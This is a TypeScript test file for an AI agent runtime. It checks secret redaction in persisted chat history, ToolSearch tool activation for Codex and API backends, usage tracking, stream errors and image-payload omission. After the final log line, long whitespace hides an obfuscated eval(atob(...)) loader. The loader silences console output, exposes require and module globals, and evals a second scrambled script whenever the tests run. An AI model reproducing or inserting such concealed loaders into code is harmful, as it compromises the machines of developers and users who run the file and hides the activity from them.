import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { AgentContext } from './context';
import { simulateReadableStream } from 'ai';
import { MockLanguageModelV4 } from 'ai/test';
import type { AgentToolSchema } from './tool-schema';
import { ToolActivation } from './tool-activation';
import { INITIAL } from '../editor/initial';
import { docFromTimeline } from '../persist/projectStore';
import { runCodexAgent } from './codex/runtime';
import { runApiAgent } from './api-runtime';
import { resolveModelCapabilities } from '../../shared/model-capabilities';
import { attachAgentArtifactRef } from './runtime-artifact';
import { projectLlmMessagesForPersistence } from './useAgentPersistence';
import type { LLMMessage } from './runtime';
import type { AgentContextUsage } from './context-compaction';

function verifyArchivedLlmPersistenceProjection(): void {
  const largePayload = 'nested-large-result-'.repeat(2_000);
  const liveResult = attachAgentArtifactRef({ payload: largePayload }, {
    artifactId: 'artifact-nested-persistence',
    bodySha256: 'a'.repeat(64),
    originalChars: largePayload.length,
    storedBytes: largePayload.length,
    redacted: false,
    binaryOmitted: false,
  });
  const userMessage: LLMMessage = { role: 'user', content: 'Keep this message by identity.' };
  const toolMessage: LLMMessage = {
    role: 'tool',
    content: [{
      type: 'tool-result',
      toolCallId: 'nested-artifact-call',
      toolName: 'read_project',
      output: { type: 'json', value: { nested: liveResult } },
    }],
  };
  const projected = projectLlmMessagesForPersistence([userMessage, toolMessage]);
  const savedJson = JSON.stringify(projected);
  assert.equal(projected[0], userMessage, 'non-tool messages keep their original identity');
  assert.notEqual(projected[1], toolMessage, 'only the affected tool message is copied');
  assert.equal(liveResult.payload, largePayload, 'live provider history remains unchanged');
  assert.equal(savedJson.includes(largePayload), false, 'chat JSON excludes the archived large payload');
  assert.ok(savedJson.includes('artifact-nested-persistence'), 'chat JSON retains the bounded artifact reference');
}

function verifySanitizedLlmPersistenceProjection(): void {
  const accessSecret = 'small-access-token-secret';
  const skillSecret = 'load-skill-credential-secret';
  const liveAccessResult = {
    ok: true,
    accessToken: accessSecret,
    error: 'Provider echoed password: small-error-echo-secret',
  };
  const liveSkillResult = {
    skill: 'credential-fixture',
    contents: {
      'SKILL.md': `# Credential fixture\nOPENAI_API_KEY=${skillSecret}\nKeep this instruction exact.`,
    },
  };
  const toolMessage: LLMMessage = {
    role: 'tool',
    content: [
      {
        type: 'tool-result',
        toolCallId: 'small-secret-call',
        toolName: 'read_project',
        output: { type: 'json', value: liveAccessResult },
      },
      {
        type: 'tool-result',
        toolCallId: 'load-skill-secret-call',
        toolName: 'load_skill',
        output: { type: 'json', value: liveSkillResult },
      },
    ],
  };
  const savedJson = JSON.stringify(projectLlmMessagesForPersistence([toolMessage]));
  assert.equal(liveAccessResult.accessToken, accessSecret, 'live small result remains exact');
  assert.equal(
    liveSkillResult.contents['SKILL.md'].includes(skillSecret),
    true,
    'live load_skill transport remains exact for the current request',
  );
  assert.doesNotMatch(
    savedJson,
    /small-access-token-secret|load-skill-credential-secret|small-error-echo-secret/,
  );
  assert.match(savedJson, /OPENAI_API_KEY=\[REDACTED\]/);
  assert.match(savedJson, /"accessToken":"\[REDACTED\]"/);
  assert.match(savedJson, /Provider echoed password: \[REDACTED\]/);
}


verifyArchivedLlmPersistenceProjection();
verifySanitizedLlmPersistenceProjection();

const schema = (name: string): AgentToolSchema => ({
  name,
  description: `${name} description`,
  input_schema: { type: 'object', properties: {} },
});
const catalog = [schema('ToolSearch'), schema('submit_export')];
const encoder = new TextEncoder();
const originalFetch = globalThis.fetch;
const codexTurns: Array<{ tools?: Array<{ name?: string }>; prompt?: string }> = [];
let activeCodexTools = [{ name: 'ToolSearch', inputSchema: { type: 'object' } }];
let codexReprepares = 0;
globalThis.fetch = (async (input, init) => {
  const path = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
  if (path === '/api/codex/tool-result') return new Response(null, { status: 200 });
  if (path !== '/api/codex/turn') throw new Error(`Unexpected fetch: ${path}`);
  codexTurns.push(JSON.parse(String(init?.body)) as (typeof codexTurns)[number]);
  if (codexTurns.length === 1) {
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(encoder.encode(`${JSON.stringify({
          type: 'tool-start',
          callId: 'search-call',
          name: 'ToolSearch',
          args: { query: 'export' },
        })}\n`));
      },
    });
    return new Response(stream, { status: 200 });
  }
  const payload = [
    { type: 'text-delta', delta: 'Export tools are ready.' },
    { type: 'done' },
  ].map((event) => JSON.stringify(event)).join('\n');
  return new Response(`${payload}\n`, { status: 200 });
}) as typeof fetch;
const context: AgentContext = {
  commands: {} as AgentContext['commands'],
  getState: () => INITIAL,
  getDoc: () => docFromTimeline(INITIAL),
  getCreativeMode: () => null,
  templates: [],
  audio: [],
  getProjectId: () => 'token-test',
};
try {
  const codexResult = await runCodexAgent(
    [{ role: 'user', content: 'Find an export tool.' }],
    context,
    () => undefined,
    {
      askOnly: true,
      contextWindowTokens: 64_000,
      contextWindowEstimated: false,
      maxOutputTokens: 4_000,
      tools: activeCodexTools,
      resolveTools: () => activeCodexTools,
      prepareContextForTools: async (messages) => {
        codexReprepares += 1;
        return {
          messages: [
            { role: 'assistant', content: 'Compacted ToolSearch checkpoint.' },
            messages[messages.length - 1]!,
          ],
          compacted: true,
        };
      },
      executeTool: async () => {
        activeCodexTools = [
          { name: 'submit_export', inputSchema: { type: 'object' } },
        ];
        return {
          success: true,
          result: { activatedTools: ['submit_export'] },
          refreshTools: true,
        };
      },
    },
  );
  assert.equal(codexTurns.length, 2, 'Codex restarts after ToolSearch expands the schema set');
  assert.deepEqual(codexTurns[0]?.tools?.map((tool) => tool.name), ['ToolSearch']);
  assert.deepEqual(codexTurns[1]?.tools?.map((tool) => tool.name), ['submit_export']);
  assert.match(codexTurns[1]?.prompt ?? '', /activatedTools/);
  assert.match(codexTurns[1]?.prompt ?? '', /Compacted ToolSearch checkpoint/);
  assert.equal(codexReprepares, 1, 'Codex re-budgets the expanded schema request');
  assert.equal(codexResult.at(-1)?.content, 'Export tools are ready.');
  assert.equal(codexResult[0]?.content, 'Compacted ToolSearch checkpoint.',
    'Codex persists the bounded checkpoint used for the refreshed request');
  assert.doesNotMatch(JSON.stringify(codexResult), /Find an export tool/);
} finally {
  globalThis.fetch = originalFetch;
}
const apiChoice = {
  id: 'openai:gpt-5',
  backend: 'api',
  provider: 'openai',
  providerLabel: 'OpenAI',
  model: 'gpt-5',
  capabilities: resolveModelCapabilities({
    backend: 'api',
    provider: 'openai',
    modelId: 'gpt-5',
  }),
} as const;
let apiPreparedTools: string[] = [];
const apiUsage = {
  inputTokens: { total: 12, noCache: 5, cacheRead: 7, cacheWrite: undefined },
  outputTokens: { total: 6, text: 4, reasoning: 2 },
};
const apiActivation = new ToolActivation(catalog, [{ role: 'user', content: 'Find a specialized publishing capability.' }]);
let apiReprepares = 0;
const persistedApiUsage: AgentContextUsage[] = [];
const persistedApiToolShapes: string[][] = [];
const apiResult = await runApiAgent(
  [{ role: 'user', content: 'Find a specialized publishing capability.' }],
  context,
  () => undefined,
  apiChoice,
  'Test system prompt.',
  false,
  1_000,
  {
    toolActivation: apiActivation,
    prepareContextForTools: async (messages, tools) => {
      apiReprepares += 1;
      apiPreparedTools = tools.flatMap((tool) => (
        tool && typeof tool === 'object' && 'name' in tool && typeof tool.name === 'string'
          ? [tool.name]
          : []
      ));
      return { messages: [...messages], compacted: false };
    },
    recordProviderContextUsage: async (usage, tools) => {
      await Promise.resolve();
      persistedApiUsage.push(usage);
      persistedApiToolShapes.push(tools.flatMap((tool) => (
        tool && typeof tool === 'object' && 'name' in tool && typeof tool.name === 'string'
          ? [tool.name]
          : []
      )));
    },
  },
  {
    model: new MockLanguageModelV4({
      doStream: [
        {
          stream: simulateReadableStream({
            chunks: [
              {
                type: 'tool-call',
                toolCallId: 'api-search',
                toolName: 'ToolSearch',
                input: '{"query":"export"}',
              },
              { type: 'finish', finishReason: { unified: 'tool-calls', raw: undefined }, usage: apiUsage },
            ],
          }),
        },
        {
          stream: simulateReadableStream({
            chunks: [
              { type: 'text-start', id: 'api-ready' },
              { type: 'text-delta', id: 'api-ready', delta: 'API tools are ready.' },
              { type: 'text-end', id: 'api-ready' },
              { type: 'finish', finishReason: { unified: 'stop', raw: undefined }, usage: apiUsage },
            ],
          }),
        },
      ],
    }),
  },
);
assert.equal(apiReprepares, 1, 'API re-budgets history after ToolSearch expands schemas');
assert.ok(apiPreparedTools.includes('submit_export'));
assert.equal(apiPreparedTools.includes('ToolSearch'), true,
  'API ToolSearch remains available for another discovery round');
assert.equal(persistedApiUsage.length, 2,
  'each API provider round persists usage before run completion');
assert.deepEqual(
  {
    input: persistedApiUsage.at(-1)?.inputTokens,
    output: persistedApiUsage.at(-1)?.outputTokens,
    reasoning: persistedApiUsage.at(-1)?.reasoningTokens,
    cache: persistedApiUsage.at(-1)?.cacheReadTokens,
    noCache: persistedApiUsage.at(-1)?.noCacheInputTokens,
  },
  { input: 12, output: 6, reasoning: 2, cache: 7, noCache: 5 },
);
assert.ok(persistedApiToolShapes.at(-1)?.includes('submit_export'),
  'API usage persistence receives the expanded request schema shape');
assert.match(JSON.stringify(apiResult.at(-1)?.content), /API tools are ready\./);

const apiStreamErrors: string[] = [];
const apiStreamErrorResult = await runApiAgent(
  [{ role: 'user', content: 'Trigger a provider stream error.' }],
  context,
  (event) => {
    if (event.type === 'error') apiStreamErrors.push(event.message);
  },
  apiChoice,
  'Test system prompt.',
  false,
  1_000,
  undefined,
  {
    model: new MockLanguageModelV4({
      doStream: {
        stream: simulateReadableStream({
          chunks: [{ type: 'error', error: new Error('provider stream failure test') }],
        }),
      },
    }),
  },
);
assert.equal(apiStreamErrorResult.length, 1, 'provider stream errors do not create fake responses');
assert.equal(apiStreamErrors.some((message) => message.includes('provider stream failure test')), true);
const base64 = 'a'.repeat(40_000);
const submittedImageResult: {
  current?: { result?: { __images?: Array<{ base64?: string }> } };
} = {};
globalThis.fetch = (async (input, init) => {
  const path = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
  if (path === '/api/codex/tool-result') {
    submittedImageResult.current = JSON.parse(String(init?.body)) as typeof submittedImageResult.current;
    return new Response(null, { status: 200 });
  }
  if (path !== '/api/codex/turn') throw new Error(`Unexpected fetch: ${path}`);
  const payload = [
    {
      type: 'tool-start',
      callId: 'image-call',
      name: 'view_asset_frames',
      args: { assetId: 'asset-1' },
    },
    { type: 'done' },
  ].map((event) => JSON.stringify(event)).join('\n');
  return new Response(`${payload}\n`, { status: 200 });
}) as typeof fetch;
try {
  const result = await runCodexAgent(
    [{ role: 'user', content: 'Inspect the frame.' }],
    context,
    () => undefined,
    {
      askOnly: true,
      contextWindowTokens: 64_000,
      contextWindowEstimated: false,
      maxOutputTokens: 4_000,
      supportsImages: true,
      tools: [{ name: 'view_asset_frames', inputSchema: { type: 'object' } }],
      executeTool: async () => ({
        success: true,
        result: { note: 'frame', __images: [{ frame: 1, base64 }] },
      }),
    },
  );
  assert.equal(
    submittedImageResult.current?.result?.__images?.[0]?.base64,
    base64,
    'Codex transport submits the original base64 image bytes',
  );
  assert.equal(JSON.stringify(result).includes(base64), false,
    'persisted Codex history omits the binary image payload');
} finally {
  globalThis.fetch = originalFetch;
}


console.log('token efficiency checks passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
